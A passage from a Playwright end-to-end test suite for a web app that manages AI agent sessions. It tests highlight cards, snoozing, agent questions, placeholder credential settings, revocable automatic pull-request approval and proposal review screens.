    await expect(page.getByTestId('pane-pdf-link')).toHaveCount(0);
    await expect.poll(() => page.frames().some((frame) => /\/files\/[0-9a-f-]+\/report\.pdf/.test(frame.url()))).toBe(true);
    // pdf.js renders it, with the page's text in its text layer.
    await expect(paneFrame(page).locator('.textLayer')).toContainText('Hello PDF');
  } else {
    await expect(page.getByTestId('pane-frame')).toHaveCount(0);
    // The new tab goes to the files host through a login of its own; a browser without a viewer may download it there.
    const fetched = context.waitForEvent('request', (request) => /\/files\/[0-9a-f-]+\/report\.pdf/.test(request.url()));
    const opened = context.waitForEvent('page');
    await page.getByTestId('pane-pdf-link').getByRole('button', { name: 'Open the PDF in a new tab' }).click();
    await fetched;
    await (await opened).close();
  }
});

test('several highlights are open at once, each until it is marked seen, and marking one starts no turn', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const prompt = 'Highlight: Merge pull request 12 by hand | Re-run the nightly job';
  await createSession(page, prompt);
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('highlight-item')).toHaveCount(2);
  await expect(page.getByTestId('highlight-card')).toHaveCount(2);
  await expect(phase(page)).toHaveAttribute('title', /2 highlights/);
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: 'Highlight: Merge pull request 12' });
  await expect(row.getByTestId('phase')).toHaveText('Waiting on you');

  // Marked seen from the list: the card in the chat shows it, and the other stays open.
  const turnsBefore = await agentMessages(page).count();
  const noticesBefore = await userMessages(page).count();
  await panel.getByTestId('highlight-item').filter({ hasText: 'Merge pull request 12' }).getByRole('button', { name: 'Seen' }).click();
  await expect(panel.getByTestId('highlight-item')).toHaveCount(1);
  await expect(page.getByTestId('highlight-card').filter({ hasText: 'Merge pull request 12' })).toHaveAttribute('data-seen', 'true');
  await expect(page.getByTestId('highlight-card').filter({ hasText: 'Re-run the nightly job' })).toHaveAttribute('data-seen', 'false');
  await expect(phase(page)).toHaveText('Waiting on you');

  // The last one, from its card in the chat: nothing waits on the user any more.
  await page.getByTestId('highlight-card').filter({ hasText: 'Re-run the nightly job' }).getByRole('button', { name: 'Seen' }).click();
  await expect(panel.getByTestId('highlight-item')).toHaveCount(0);
  await expect(phase(page)).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');
  // No turn started, and the agent wasn't told: the chat has nothing new, and the session is idle.
  await page.waitForTimeout(500);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  expect(await agentMessages(page).count()).toBe(turnsBefore);
  expect(await userMessages(page).count()).toBe(noticesBefore);

  // Seen stays seen after a reload.
  await page.reload();
  await expect(page.getByTestId('highlight-card')).toHaveCount(2);
  await expect(page.getByTestId('highlight-card').first()).toHaveAttribute('data-seen', 'true');
  await expect(page.getByTestId('highlight-item')).toHaveCount(0);
});

test('a highlight the way codex-acp reports it shows as a card too, after a reload as well', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Highlight (codex): Your question about mise tools: use mise use | Merge pull request 12 by hand');
  // Its own title, the input wrapped with the server and tool, the result as rawOutput: still cards, one for each call.
  await expect(page.getByTestId('highlight-card')).toHaveCount(2);
  await expect(page.getByTestId('highlight-card').first()).toContainText('Your question about mise tools');
  await expect(page.getByTestId('highlight-card').last()).toContainText('Merge pull request 12');
  await expect(page.getByTestId('tool-call').filter({ hasText: 'highlight' })).toHaveCount(0);
  await expect(page.getByTestId('side-panel').getByTestId('highlight-item')).toHaveCount(2);

  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('highlight-card')).toHaveCount(2);
  await page.getByTestId('highlight-card').last().getByRole('button', { name: 'Seen' }).click();
  await expect(page.getByTestId('highlight-card').last()).toHaveAttribute('data-seen', 'true');
  await expect(page.getByTestId('highlight-card').first()).toHaveAttribute('data-seen', 'false');
});

test('a highlight retried after a failed call shows as the retry\'s card, not the failed one\'s', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Highlight (retry): Merge pull request 12 by hand');
  // The result of the retry names no highlight, so it's matched by text: the failed call has the same text and mustn't take it.
  await expect(page.getByTestId('highlight-card')).toHaveCount(1);
  const failed = page.getByTestId('tool-call').filter({ hasText: 'highlight' });
  await expect(failed).toHaveCount(1);
  await expect(failed).toHaveAttribute('data-status', 'failed');
  const order = await page.getByTestId('transcript').locator('[data-testid="tool-call"], [data-testid="highlight-card"]').evaluateAll((nodes) => nodes.map((node) => node.getAttribute('data-testid')));
  expect(order).toEqual(['tool-call', 'highlight-card']);
});

test('a highlight that could not be marked seen says so, and can be tried again', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Highlight: Re-run the nightly job');
  const item = page.getByTestId('side-panel').getByTestId('highlight-item');
  let failing = true;
  await page.route('**/highlights/*/seen', (route) => (failing ? route.fulfill({ status: 500, json: { error: { code: 'internal', message: 'database unavailable' } } }) : route.fallback()));
  await item.getByRole('button', { name: 'Seen' }).click();
  await expect(item.getByTestId('highlight-error')).toContainText('database unavailable');
  await expect(item.getByRole('button', { name: 'Seen' })).toBeEnabled();
  failing = false;
  await item.getByRole('button', { name: 'Seen' }).click();
  await expect(page.getByTestId('side-panel').getByTestId('highlight-item')).toHaveCount(0);
  await expect(page.getByTestId('highlight-card')).toHaveAttribute('data-seen', 'true');
});

test('a highlight the agent takes back leaves the for-you list, and its card stays muted with the reason', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Highlight (retract): Merge pull request 12 by hand | It was pull request 21, not 12');
  const card = page.getByTestId('highlight-card');
  await expect(card).toHaveCount(1);
  await expect(card).toHaveAttribute('data-retracted', 'true');
  await expect(card.getByTestId('highlight-retraction')).toHaveText('Retracted: It was pull request 21, not 12');
  await expect(card).toContainText('Merge pull request 12 by hand');
  await expect(card.getByRole('button', { name: 'Seen' })).toHaveCount(0);
  // Not for the user any more: no list item, and nothing waits on them.
  await expect(page.getByTestId('highlight-item')).toHaveCount(0);
  await expect(phase(page)).toHaveText('Idle');
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: 'Highlight (retract)' });
  await expect(row.getByTestId('phase')).toHaveText('Idle');

  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('highlight-card')).toHaveAttribute('data-retracted', 'true');
  await expect(page.getByTestId('highlight-item')).toHaveCount(0);
});

test('snoozing a highlight moves it to the Snoozed group, out of what waits, and starts no turn', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  // Its own highlight texts: the session list is one page, and a row is found by its title, so this test's must not
  // share a prefix with another test's session.
  await createSession(page, 'Highlight: Snooze the deploy check | Re-run the nightly job');
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('highlight-item')).toHaveCount(2);
  await expect(phase(page)).toHaveAttribute('title', /2 highlights/);
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: 'Snooze the deploy check' });

  const turnsBefore = await agentMessages(page).count();
  const noticesBefore = await userMessages(page).count();
  await panel.getByTestId('highlight-item').filter({ hasText: 'Snooze the deploy check' }).getByRole('button', { name: 'Snooze' }).click();
  await page.getByRole('menuitem', { name: 'In an hour' }).click();

  // Out of what waits on the user, into a group folded away under it.
  await expect(panel.getByTestId('highlight-item')).toHaveCount(1);
  await expect(phase(page)).toHaveAttribute('title', /1 highlight/);
  const toggle = panel.getByTestId('snoozed-toggle');
  await expect(toggle).toHaveText(/Snoozed \(1\)/);
  await expect(panel.getByTestId('snoozed-items')).toHaveCount(0);
  // Its card in the chat says it's put off, and keeps Seen.
  const card = page.getByTestId('highlight-card').filter({ hasText: 'Snooze the deploy check' });
  await expect(card).toHaveAttribute('data-snoozed', 'true');
  await expect(card).toContainText('Snoozed until');
  await expect(card.getByRole('button', { name: 'Seen' })).toBeVisible();

  // Unfolded: its text, until when, and Seen and Snooze again.
  await toggle.click();
  const snoozed = panel.getByTestId('snoozed-item');
  await expect(snoozed).toHaveCount(1);
  await expect(snoozed).toContainText('Snooze the deploy check');
  await expect(snoozed.getByTestId('highlight-snoozed-until')).toContainText('until');
  await expect(snoozed.getByRole('button', { name: 'Snooze' })).toBeVisible();

  // Put the other off too: nothing waits on the user, and no turn ran for either.
  await panel.getByTestId('highlight-item').getByRole('button', { name: 'Snooze' }).click();
  await page.getByRole('menuitem', { name: 'In an hour' }).click();
  await expect(panel.getByTestId('highlight-item')).toHaveCount(0);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(2\)/);
  await expect(phase(page)).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');
  await page.waitForTimeout(500);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  expect(await agentMessages(page).count()).toBe(turnsBefore);
  expect(await userMessages(page).count()).toBe(noticesBefore);

  // Seen from the group is done with it for good, and stays so after a reload.
  await panel.getByTestId('snoozed-item').filter({ hasText: 'Snooze the deploy check' }).getByRole('button', { name: 'Seen' }).click();
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);
  await expect(card).toHaveAttribute('data-seen', 'true');
  await page.reload();
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);
  await expect(card).toHaveAttribute('data-seen', 'true');
});

test('a snoozed highlight comes back at its time, without a reload', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Highlight: Re-run the nightly job');
  const panel = page.getByTestId('side-panel');
  const item = panel.getByTestId('highlight-item');
  await expect(item).toHaveCount(1);

  // Put off for a moment: the check the UI's choices never need brings it back when its time passes.
  const [highlight] = await (await page.request.get(`/api/v1/sessions/${id}/highlights`)).json();
  await page.request.post(`/api/v1/sessions/${id}/highlights/${highlight.id}/snooze`, {
    data: { until: new Date(Date.now() + 3000).toISOString() },
  });
  await expect(item).toHaveCount(0);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);
  await expect(phase(page)).toHaveText('Idle');

  // Back among what waits on the user, with nothing reloaded.
  await expect(item).toHaveCount(1);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveCount(0);
  await expect(phase(page)).toHaveText('Waiting on you');
  await expect(page.getByTestId('highlight-card')).toHaveAttribute('data-snoozed', 'false');
});

test('snoozing a highlight again pushes it further out, past the first time', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Highlight: Check the deploy after the nightly job');
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('highlight-item')).toHaveCount(1);
  const [highlight] = await (await page.request.get(`/api/v1/sessions/${id}/highlights`)).json();
  const snoozeFor = (ms: number) =>
    page.request.post(`/api/v1/sessions/${id}/highlights/${highlight.id}/snooze`, {
      data: { until: new Date(Date.now() + ms).toISOString() },
    });

  await snoozeFor(2000);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);
  // Pushed a few seconds further out, as Snooze again does: the first time passing doesn't bring it back.
  await snoozeFor(6000);
  await page.waitForTimeout(2500);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);
  await expect(panel.getByTestId('highlight-item')).toHaveCount(0);

  // And it comes back at the time it was pushed to.
  await expect(panel.getByTestId('highlight-item')).toHaveCount(1);
  await expect(panel.getByTestId('snoozed-toggle')).toHaveCount(0);
});

test('the agent can still take back a highlight the user has snoozed', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Highlight: Merge pull request 12 by hand');
  const panel = page.getByTestId('side-panel');
  await panel.getByTestId('highlight-item').getByRole('button', { name: 'Snooze' }).click();
  await page.getByRole('menuitem', { name: 'In an hour' }).click();
  await expect(panel.getByTestId('snoozed-toggle')).toHaveText(/Snoozed \(1\)/);

  // Snoozing isn't seeing it: the agent takes it back, and it leaves the user's list for good.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Retract the highlight: It was pull request 21, not 12');
  await box.press('Enter');
  const card = page.getByTestId('highlight-card');
  await expect(card).toHaveAttribute('data-retracted', 'true');
  await expect(card.getByTestId('highlight-retraction')).toHaveText('Retracted: It was pull request 21, not 12');
  await expect(panel.getByTestId('snoozed-toggle')).toHaveCount(0);
  await expect(panel.getByTestId('snoozed-item')).toHaveCount(0);
});

test('a question the agent withdraws closes, with a note in the chat, and stops counting as waiting', async ({ page }) => {
  await createSession(page, 'Withdraw the question: The user answered in the chat');
  await expect(page.getByTestId('notice')).toContainText('Withdrawn: The user answered in the chat');
  await expect(page.getByTestId('question-card')).toHaveCount(0);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(phase(page)).toHaveText('Idle');
  // The agent was told nothing: the answer would have come as a message, and the chat has none.
  await expect(page.getByText('sloppod: the user dismissed your question')).toHaveCount(0);
});

test('on a narrow screen the folded panel says how many highlights wait', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  await createSession(page, 'Highlight: One thing for you | Another thing for you');
  await expect(page.getByTestId('waiting-summary-text')).toHaveText('2 highlights for you');
});

test('questions asked in separate requests show one after another', async ({ page }) => {
  await createSession(page, 'Use ask_user twice');
  await expect(questionCard(page)).toHaveCount(1);
  await expect(questionCard(page)).toContainText('Which backoff strategy should reconnects use?');
  await expect(questionCard(page).getByTestId('questions-queued')).toHaveText('One more request after this');
  // A request with one question has no steps.
  await expect(questionCard(page).getByTestId('question-step')).toHaveCount(0);

  await questionField(page, 'question_0').getByRole('radio', { name: /Fixed/ }).check();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(questionCard(page)).toContainText('Which tests should I add?');
  await expect(questionCard(page).getByTestId('questions-queued')).toHaveCount(0);
  await expect(questionField(page, 'question_0').getByRole('checkbox', { name: /Unit/ })).not.toBeChecked();
  await questionField(page, 'question_0').getByRole('checkbox', { name: /Unit/ }).check();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(questionCard(page)).toHaveCount(0);
  await expect(agentMessages(page).filter({ hasText: 'Thanks, going with that. Backoff: Fixed.' })).toBeVisible();
  await expect(agentMessages(page).filter({ hasText: 'Thanks, going with that. Tests: Unit.' })).toBeVisible();
});

test('an answer given while the agent is replying waits for the reply, and outlives a stop', async ({ page }) => {
  await createSession(page, 'Ask me, then keep talking');
  await expect(questionCard(page)).toBeVisible();
  await questionField(page, 'question_0').getByRole('radio', { name: /Fixed/ }).check();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(questionCard(page)).toHaveCount(0);
  // It isn't shown in the middle of the agent's reply, which would split it.
  await expect(page.getByTestId('system-notice')).toHaveCount(0);

  // Stopped before the agent took it, the answer still reaches it.
  await page.getByRole('textbox', { name: 'Prompt' }).focus();
  await page.keyboard.press('Escape');
  await expect(page.getByTestId('system-notice')).toContainText('the user answered your question');
  await expect(agentMessages(page).filter({ hasText: 'Thanks, going with that. Backoff: Fixed.' })).toBeVisible();
});

test('shows an open question again after a reload', async ({ page }) => {
  await createSession(page, 'Ask me something, then reload');
  await expect(questionCard(page)).toBeVisible();
  await page.reload();
  await expect(questionCard(page)).toBeVisible();
  await questionField(page, 'question_0_custom').getByRole('textbox').fill('Whatever you think is best');
  await questionCard(page).getByRole('button', { name: 'Next' }).click();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(agentMessages(page).filter({ hasText: 'Backoff: Whatever you think is best.' })).toBeVisible();
});

test('two identical questions asked separately stay two questions', async ({ page }) => {
  await createSession(page, 'Use ask_user to ask me the same question twice');
  await expect(questionCard(page)).toBeVisible();
  await expect(questionCard(page).getByTestId('questions-queued')).toHaveText('One more request after this');
  await questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ }).check();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  // The second one is still open, with nothing of the first one's answer in it.
  await expect(questionCard(page)).toBeVisible();
  await expect(questionCard(page).getByTestId('questions-queued')).toHaveCount(0);
  await expect(questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ })).not.toBeChecked();
  await questionField(page, 'question_0').getByRole('radio', { name: /Fixed/ }).check();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(questionCard(page)).toBeHidden();
});

test('a half-given answer stays through a dropped connection and a reload', async ({ page }) => {
  // Every connection goes through here, so the test can drop one, as a flaky network would.
  const sockets: WebSocketRoute[] = [];
  await page.routeWebSocket(/\/acp$/, (socket) => {
    socket.connectToServer();
    sockets.push(socket);
  });
  await createSession(page, 'Please ask me how to do it');
  await expect(questionCard(page)).toBeVisible();
  await questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ }).check();
  await questionCard(page).getByRole('button', { name: 'Next' }).click();
  await questionField(page, 'question_1').getByRole('checkbox', { name: /Unit/ }).check();

  // While the connection is down the question stays, greyed out, and can't be answered.
  await sockets.at(-1)!.close();
  await expect(questionCard(page)).toHaveAttribute('data-stale', 'true');
  await expect(questionCard(page).getByTestId('question-reconnecting')).toBeVisible();
  await expect(questionCard(page).getByRole('button', { name: 'Answer' })).toBeDisabled();
  // Once it's back, it's the same question, answer and step included.
  await expect(questionCard(page)).not.toHaveAttribute('data-stale', 'true');
  await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');
  await expect(questionField(page, 'question_1').getByRole('checkbox', { name: /Unit/ })).toBeChecked();

  await page.reload();
  await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');
  await expect(questionField(page, 'question_1').getByRole('checkbox', { name: /Unit/ })).toBeChecked();
  await questionCard(page).getByRole('button', { name: 'Back' }).click();
  await expect(questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ })).toBeChecked();
  await questionCard(page).getByRole('button', { name: 'Next' }).click();
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(agentMessages(page).filter({ hasText: 'Backoff: Exponential.' })).toContainText('Tests: Unit.');

  // Answered, it's forgotten: nothing is kept for the next question.
  const kept = await page.evaluate(() => Object.keys(localStorage).filter((key) => key.startsWith('sloppod.answer.')));
  expect(kept).toEqual([]);
});

// Last, because it changes the mock's credentials; it puts them back at the end.
test('manages credentials and nudges when they are missing', async ({ page }) => {
  const section = (kind: string) => page.getByTestId(`credentials-${kind}`);
  const row = (kind: string, name: string) => section(kind).getByTestId('credential').filter({ hasText: name });
  const confirmDelete = async (kind: string, name: string) => {
    await row(kind, name).getByRole('button', { name: `Delete ${name}` }).click();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    await expect(row(kind, name)).toHaveCount(0);
  };
  async function add(kind: string, noun: string, fields: Record<string, string>) {
    await section(kind).getByRole('button', { name: `Add ${noun}` }).click();
    for (const [label, value] of Object.entries(fields)) {
      await section(kind).getByLabel(label, { exact: true }).fill(value);
    }
    await section(kind).getByRole('button', { name: 'Save' }).click();
    await expect(row(kind, fields.Name)).toBeVisible();
  }

  await page.goto('/settings');
  await expect(page.getByTestId('session-subtitle')).toHaveText('Signed in as bo0tzz');
  await expect(page.getByTestId('current-user')).toHaveText('Signed in as bo0tzz');
  const build = page.getByTestId('runtime-build');
  await expect(build).toHaveText('sloppod 0.0.1-main.1');
  await expect(build).toHaveAttribute('title', 'Built from 11396d515413b2bec5e7c052b06d5df78cc68052');
  await expect(build).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/commit/11396d515413b2bec5e7c052b06d5df78cc68052');
  await expect(row('claude', 'Personal').getByTestId('default-badge')).toBeVisible();
  await expect(row('github-app', 'sloppod-dev')).toContainText('App ID: 1234567');

  // A GitHub App's webhook secret is set and cleared from its row, and never shown (#204).
  const app = row('github-app', 'sloppod-dev');
  await expect(app.getByTestId('webhook-status')).toHaveText('No webhook: GitHub is polled');
  await app.getByRole('button', { name: 'Set webhook secret' }).click();
  await expect(app.getByTestId('webhook-form')).toContainText('/webhooks/github');
  await app.getByLabel('Webhook secret').fill('hook-secret');
  await app.getByRole('button', { name: 'Save' }).click();
  await expect(app.getByTestId('webhook-status')).toHaveText('Webhook secret set');
  await expect(app.getByTestId('webhook-form')).toHaveCount(0);
  await expect(page.getByText('hook-secret')).toHaveCount(0);
  await app.getByRole('button', { name: 'Change webhook secret' }).click();
  await app.getByRole('button', { name: 'Clear' }).click();
  await expect(app.getByTestId('webhook-status')).toHaveText('No webhook: GitHub is polled');

  // A new kind's first credential becomes its default; secrets are never shown.
  await add('memini', 'memini server', { Name: 'Home', URL: 'https://memini.example.com', 'Admin key': 'top-secret-key' });
  await expect(row('memini', 'Home')).toContainText('URL: https://memini.example.com');
  await expect(row('memini', 'Home').getByTestId('default-badge')).toBeVisible();
  await expect(page.getByText('top-secret-key')).toHaveCount(0);

  await add('claude', 'Claude account', { Name: 'Work', Token: 'sk-ant-oat-work' });
  await expect(row('claude', 'Work').getByTestId('default-badge')).toHaveCount(0);
  await row('claude', 'Work').getByRole('button', { name: 'Make default' }).click();
  await expect(row('claude', 'Work').getByTestId('default-badge')).toBeVisible();
  await expect(row('claude', 'Personal').getByTestId('default-badge')).toHaveCount(0);

  await confirmDelete('memini', 'Home');
  await confirmDelete('claude', 'Personal');
  await confirmDelete('claude', 'Work');
  await confirmDelete('github-app', 'sloppod-dev');
  await expect(section('claude')).toContainText('No Claude account yet');

  await page.goto('/');
  await expect(page.getByTestId('nudge-claude')).toBeVisible();
  await expect(page.getByTestId('nudge-repos')).toBeVisible();

  // Without a Claude account the runtime refuses to start a session; the message stays.
  await page.goto('/new');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('This should not start');
  await box.press('Enter');
  await expect(page.getByTestId('composer-error')).toContainText('No Claude account is configured');
  await expect(box).toHaveValue('This should not start');
  await page.getByTestId('composer-error').getByRole('link', { name: 'Add one in settings' }).click();
  await expect(page).toHaveURL(/\/settings$/);

  await add('claude', 'Claude account', { Name: 'Personal', Token: 'sk-ant-oat-personal' });
  await add('github-app', 'GitHub App', {
    Name: 'sloppod-dev',
    'App ID': '1234567',
    'Private key': '-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----',
  });
  await page.goto('/');
  await expect(page.getByTestId('session-row').first()).toBeVisible();
  await expect(page.getByTestId('nudge-claude')).toHaveCount(0);
  await expect(page.getByTestId('nudge-repos')).toHaveCount(0);
});

test('a session whose pull requests are approved automatically', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Approve its pull requests automatically' }).click();
  await expect(page.getByTestId('info-auto-approval')).toHaveText('Its pull requests are approved automatically');
  await finishTurn(page);
  await expect(page.getByTestId('system-notice')).toContainText(/github\.com\/bo0tzz\/sloppod\/pull\/\d+/);
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  expect(proposals[0].decided_by).toMatch(/^standing-approval:/);
  expect(proposals[0].payload.auto_merge).toBe(true);

  // Another session isn't covered while this one's approval is live.
  await createSession(page, 'Propose another PR for sloppod');
  await finishTurn(page);
  await expect(page.getByTestId('proposal-card')).toHaveAttribute('data-status', 'pending');

  // Settings lists it by session, and revokes it.
  await page.goto('/settings');
  const section = page.getByTestId('standing-approvals');
  await expect(section.getByTestId('standing-approval')).toContainText('Pull requests from Propose a PR for sloppod');
  await section.getByRole('button', { name: 'Revoke' }).click();
  await expect(section.getByTestId('standing-approval')).toHaveCount(0);
});

test('a stale Stop never turns automatic approval on', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod, stale menu');
  await (await sessionDetails(page)).getByRole('button', { name: 'Approve its pull requests automatically' }).click();
  const stop = page.getByTestId('side-panel').getByRole('button', { name: 'Stop approving its pull requests' });
  await expect(stop).toBeVisible();
  // Another tab revokes it while this one still says Stop.
  const approvals: { id: string; session_id?: string }[] = await (await page.request.get('/api/v1/standing-approvals')).json();
  for (const approval of approvals.filter((a) => a.session_id === id)) {
    await page.request.delete(`/api/v1/standing-approvals/${approval.id}`);
  }
  await stop.click();
  await expect(page.getByTestId('info-auto-approval')).toHaveText('You approve its pull requests');
  const after: { session_id?: string }[] = await (await page.request.get('/api/v1/standing-approvals')).json();
  expect(after.filter((a) => a.session_id === id)).toHaveLength(0);
});

test('stopping automatic approval revokes every approval of the session', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod twice approved');
  for (const target of [undefined, 'bo0tzz/sloppod']) {
    const created = await page.request.post('/api/v1/standing-approvals', {
      data: { kind: 'github.pr.create', session_id: id, target, edits: { auto_merge: true } },
    });
    expect(created.ok()).toBe(true);
  }
  await page.reload();
  await (await sessionDetails(page)).getByRole('button', { name: 'Stop approving its pull requests' }).click();
  await expect
    .poll(async () => {
      const approvals: { session_id?: string }[] = await (await page.request.get('/api/v1/standing-approvals')).json();
      return approvals.filter((a) => a.session_id === id).length;
    })
    .toBe(0);
  await expect(page.getByTestId('info-auto-approval')).toHaveText('You approve its pull requests');
});

test('a stale copy of a proposal does not undo its approval', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const pr = page.getByTestId('proposal-card').and(page.locator('[data-kind="github.pr.create"]'));
  await expect(pr).toHaveAttribute('data-status', 'pending');

  // From now on, listing proposals returns what it did before the approval, like a refetch that was slower than
  // the approval. A marker proposal shows when that list has been applied.
  const stale: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const marker: Proposal = {
    id: 'stale-list-marker',
    session_id: id,
    kind: 'kube.apply',
    status: 'pending',
    payload: {},
    created_at: new Date().toISOString(),
  };
  await page.route(
    (url) => url.pathname === '/api/v1/proposals',
    (route) => route.fulfill({ json: [...stale, marker] }),
  );

  await pr.getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();
  await expect(pr).toBeHidden();

  // A reconnect refetches proposals.
  await page.request.post('/_mock/drop');
  await expect(page.getByTestId('proposal-card').and(page.locator('[data-kind="kube.apply"]'))).toBeVisible();
  await expect(pr).toBeHidden();
});

test('wide screens show what waits on the user in a side panel', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Propose a PR for sloppod');
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('permission-request')).toBeVisible();
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('File issues for sloppod');
  await box.press('Enter');

  await expect(panel.getByTestId('proposal-card')).toHaveCount(2);
  await expect(page.getByTestId('proposals-bar')).toHaveCount(0);

  // Without the room for both, several proposals fold into the bar above the composer.
  await page.setViewportSize({ width: 1280, height: 1000 });
  await expect(panel).toHaveCount(0);
  await expect(page.getByTestId('proposals-bar')).toContainText('2 proposals to review');
});

test("the next proposal waiting shows its own review history, not the last one's", async ({ page }) => {
  const id = await createSession(page, 'Propose a reviewed PR for sloppod');
  const put = await page.request.put(`/api/v1/sessions/${id}/review`, { data: { review: 'required' } });
  expect(put.status()).toBe(200);
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Propose another reviewed PR for sloppod');
  await box.press('Enter');
  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(page.getByTestId('proposals-bar')).toContainText('2 proposals to review');

  await page.getByTestId('proposals-bar').getByRole('button', { name: 'Review' }).click();
  const history = page.getByTestId('review-history');
  await history.getByText('Review by Codex').click();
  const rounds = history.getByTestId('review-round');
  await expect(rounds).toHaveCount(2);
  const first = await rounds.first().textContent();
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();

  // The next one opens in its place with its history folded, and its own rounds once opened.
  await expect(page.getByTestId('proposal-previous')).toBeVisible();
  await expect(rounds).toHaveCount(0);
  await history.getByText('Review by Codex').click();
  await expect(rounds).toHaveCount(2);
  expect(await rounds.first().textContent()).not.toBe(first);
});

test('deciding a proposal moves on to the next one waiting', async ({ page }) => {
  await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('File issues for sloppod');
  await box.press('Enter');
  await expect(page.getByTestId('proposals-bar')).toContainText('2 proposals to review');

  // The bar's Review opens the oldest one straight away; the list is a tap away for picking another.
  await page.getByTestId('proposals-bar').getByRole('button', { name: 'List' }).click();
  await expect(page.getByRole('dialog').getByTestId('proposal-card')).toHaveCount(2);
  await page.keyboard.press('Escape');
  await page.getByTestId('proposals-bar').getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-title')).toHaveText('Reconnect the ACP socket with exponential backoff');
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();

  // The oldest one decided, the issues show in its place, saying what became of the pull request.
  await expect(detail.getByTestId('issue-draft')).toHaveCount(3);
  const previous = page.getByTestId('proposal-previous');
  await expect(previous).toContainText(/(Approved|Opened): pull request/);
  await expect(previous).toContainText('Reconnect the ACP socket with exponential backoff');
  await page.getByRole('button', { name: 'File 3 issues' }).click();

  await expect(detail).toBeHidden();
  await expect(page.getByTestId('proposal-card')).toHaveCount(0);
});

test('the sidebar folds away on narrow screens', async ({ page }) => {
  const sidebar = page.getByRole('navigation', { name: 'Sessions' });
  await page.setViewportSize({ width: 900, height: 800 });
  await createSession(page, 'Fold the sidebar away in sloppod');
  await expect(sidebar).toHaveCount(0);

  // It slides open, and its header's buttons sit still until it's wide enough for them, then move: clicked before it's
  // open, a click lands where a button was, not where it is.
  const show = async () => {
    await page.getByRole('button', { name: 'Show sessions' }).click();
    await sidebar.evaluate((nav) =>
      Promise.allSettled(nav.ownerDocument.getAnimations().filter((a) => a instanceof CSSTransition).map((a) => a.finished)),
